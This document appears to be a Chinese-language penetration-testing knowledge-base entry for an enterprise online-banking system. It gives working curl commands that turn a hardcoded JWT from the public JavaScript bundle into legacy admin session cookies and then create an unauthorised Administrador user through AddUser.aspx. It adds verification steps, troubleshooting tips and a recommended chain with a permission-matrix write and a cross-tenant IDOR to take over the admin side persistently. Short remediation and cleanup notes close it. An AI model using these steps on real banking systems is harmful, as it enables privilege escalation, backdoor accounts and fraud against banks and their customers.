# legacy AddUser.aspx：匿名 legacy 会话未授权创建 Administrator 角色用户

## 漏洞原理
企业网银 `/obe/` SPA 与同 host 的 legacy ASP.NET WebForms 管理端共用一套会话体系：

- `/obe/api/usuarios/legacy-token` 接受**从公开 SPA bundle 里拿到的硬编码 JWT**，
  直接签发 legacy 管理会话（`ASP.NET_SessionId` + `ICBOWebLogin`），
  不校验角色、不校验企业归属、不要求口令。
- 管理页 `/Pages/Administration/AddUser.aspx` 对这套会话**不做页面级授权**，
  照常渲染建号表单，并把 `AdminDropDownList`（`true`=Administrador）作为普通表单字段暴露。
- `linkButtonConfirmar` 回发时服务端直接落库，**无 CDA（交易二次签名）、无令牌挑战、无审批流**。

结果：零账号可在管理端植入一个 `Administrador` 角色用户，`ViewUsers` 网格回显
`Administrador=Si / Estado=Pendiente`，即**提权配置已持久化**。

## 前置条件
1. 目标是 OBE 形态企业网银：`/obe/` SPA + `/Pages/Administration/*.aspx` legacy 管理端 + `/obe/api/usuarios/legacy-token`。
2. 能从 `/obe/` 公开 JS bundle 提取硬编码 HS256 JWT（生产 token，`exp` 往往在十几年后）。
   已登录的任意企业账号会话也可替代。
3. 零口令、零真实客户账号。
4. 有系统代理 / Clash fake-ip 时**必须直连**：`curl --noproxy '*'`、`requests.Session().trust_env = False`，
   否则代理页会造出假 200 / 假登录页。限速 ≥3s/请求。

## Step 0 — 换 legacy 管理会话
```bash
export HOST=<OBE_HOST>
curl -sS --noproxy '*' -i "https://$HOST/obe/api/usuarios/legacy-token" \
  -H "Authorization: <PUBLIC_BUNDLE_JWT>" \
  -H 'Accept: application/json'
```
期望 200：
```json
{"cookies":["ASP.NET_SessionId=...","ICBOWebLogin=..."],"debeCambiarContrasenia":true}
```
要点：
- 头是 `Authorization: <JWT>`，**不加 `Bearer `**（加了 401）。
- 两个 cookie 必须同时带上，只带 `ASP.NET_SessionId` 会被打回登录页（200 但正文是登录页）。

## Step 1 — 取建号表单契约
```bash
curl -sS --noproxy '*' -b "ASP.NET_SessionId=$SID; ICBOWebLogin=$LOGIN" \
  "https://$HOST/Pages/Administration/AddUser.aspx" -o adduser_get.html
```
成立判据：
- HTTP 200，约 100KB 量级页面（实测同类目标 105483B）；
- 含 `__VIEWSTATE` / `__EVENTVALIDATION`；
- 含 `ctl00$MainHolder$UserPersonalInformation$*` 输入组；
- 含 `AdminDropDownList`，选项 `true` = `Administrador` / `false` = `No Administrador`；
- **没有口令字段**（密码走后续激活/改密流程）。

## Step 2 — 提交建号（写操作）
```bash
curl -sS --noproxy '*' -b "ASP.NET_SessionId=$SID; ICBOWebLogin=$LOGIN" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode "__VIEWSTATE=$VIEWSTATE" \
  --data-urlencode "__EVENTVALIDATION=$EVENTVALIDATION" \
  --data-urlencode "__EVENTTARGET=ctl00\$MainHolder\$linkButtonConfirmar" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$UsernameTextBox=svtest8776" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$CUILTextBox=20888776401" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$FirstNameTextBox=SEGURIDAD" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$LastNameTextBox=PRUEBATECNICA" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$DocumentationNumberTextBox=88877640" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$MailTextBox=<自有可控邮箱>" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$MailTextBoxConfirmation=<同上>" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$WorkTelephoneNumberTextBox=1140001234" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$CellPhoneNumberTextBox=1140005678" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$CountryDropDownList=080" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$DocumentTypeDropDownList=4" \
  --data-urlencode "ctl00\$MainHolder\$UserPersonalInformation\$AdminDropDownList=true" \
  "https://$HOST/Pages/Administration/AddUser.aspx" -o adduser_post.html
```
成立判据：
- HTTP 200，正文含 **`El usuario fue agregado correctamente.`**（西语界面）或等价成功文案；
- 未出现 CDA / Token 二次校验挑战页；
- 响应体积明显小于 GET（整页回发，实测 44688B vs 105483B）。

`AdminDropDownList=true` 是本漏洞的提权点；传 `false` 只建普通用户。

## Step 3 — 持久化验证（必做）
```bash
curl -sS --noproxy '*' -b "ASP.NET_SessionId=$SID; ICBOWebLogin=$LOGIN" \
  "https://$HOST/Pages/Administration/ViewUsers.aspx" -o viewusers.html
grep -o 'PRUEBATECNICA[^<]*' viewusers.html
```
成立判据：网格出现新行，形如
`[SEGURIDAD, PRUEBATECNICA, <CUIL>, Si, 10/11/2026, Pendiente]`，
即 `Administrador=Si`、`Estado=Pendiente`；行内动作含 `Modificar / Claves / Borrar / Generar CET`。
只有「Step2 成功文案 + Step3 网格行」同时成立，才算真实落库（排除回显假象）。

## Step 4 — 边界：新号暂不可直接登录
- `AddUser.aspx` 表单无口令字段；
- `/Pages/Administration/ConfigurePasswords.aspx` 的 `rdBtn_change`（Cambio de Clave）
  在服务端 `disabled="disabled"`，仅 `lock/unlock` 可用。

结论：建号后账号停留在 `Pendiente`，**未直接获得可登录口令**。要拿凭据需另找激活/改密路径
（同 host 的改密路径已证否，不要重复试）。

## 清理 / 回滚
- 同会话在 `ViewUsers` 行内 `Borrar` 可删除测试账号；
- 若未回滚，交付报告必须标注遗留账号名并通知蓝队清理（本类测试账号是真实业务库里的垃圾数据）。

## 失败常见原因
1. **代理 / fake-ip** 造成假 200 或假登录页 —— 第一嫌疑，一律 `--noproxy '*'`。
2. 只带 `ASP.NET_SessionId`，漏 `ICBOWebLogin` → 200 但是登录页 HTML。
3. `__VIEWSTATE` / `__EVENTVALIDATION` 用了上一次的旧值 → 每次 POST 前重新 GET。
4. `__EVENTTARGET` 不是 `ctl00$MainHolder$linkButtonConfirmar` → 200 但无成功文案。
5. `AdminDropDownList` 传了 `false` → 建成普通用户，无提权效果。
6. `CUILTextBox` / `DocumentationNumberTextBox` 位数或格式不合服务端校验
   （CUIL 11 位、前缀 20/23/24/27；证件号 8 位）。
7. `legacy-token` 加了 `Bearer ` 前缀 → 401。
8. 未做 Step3 验证就下结论：成功文案可能被整页回发吞掉，必须看 `ViewUsers` 网格。

## 影响面
- 零账号可在管理端持久化植入 `Administrador` 角色账号（`Estado=Pendiente`），
  配合激活/改密路径即可完成管理面接管；
- 建号无 CDA、无审批、无二次确认，受害者侧无提示；
- 可批量植入多个管理账号，构成持久后门与横向入口。

## 关联打法
同一套 legacy 会话在本 host 上还有两个已验证写面，可组合使用：
- `/Pages/Administration/Permission.aspx` —— 权限矩阵未授权写入
  （KB `obe-legacy-permission-aspx-unauth-write-grant-account-perms`）；
- `/Pages/Administration/UpdateAccount.aspx?PageLinkData=<n>` —— 全局账户行号跨企业 IDOR
  （KB `obe-legacy-updateaccount-pagelinkdata-cross-tenant-idor`）。

推荐顺序：先用 `ViewUsers` / `UpdateAccount` 测绘用户与账户行序 → `AddUser` 植入管理账号
→ `Permission.aspx` 给该账号授予目标账户操作权限。

## 修复要点
- legacy 管理页做页面级授权 + 按会话企业/角色强校验，禁止 SPA 会话直通管理端。
- `legacy-token` 不得签发管理会话；公开 bundle 内 JWT 立即移除并轮换。
- `AdminDropDownList` 角色位服务端必须二次鉴权，建号/角色变更走审批流。
- 建号写操作加 CDA 二次确认、服务端审计与告警。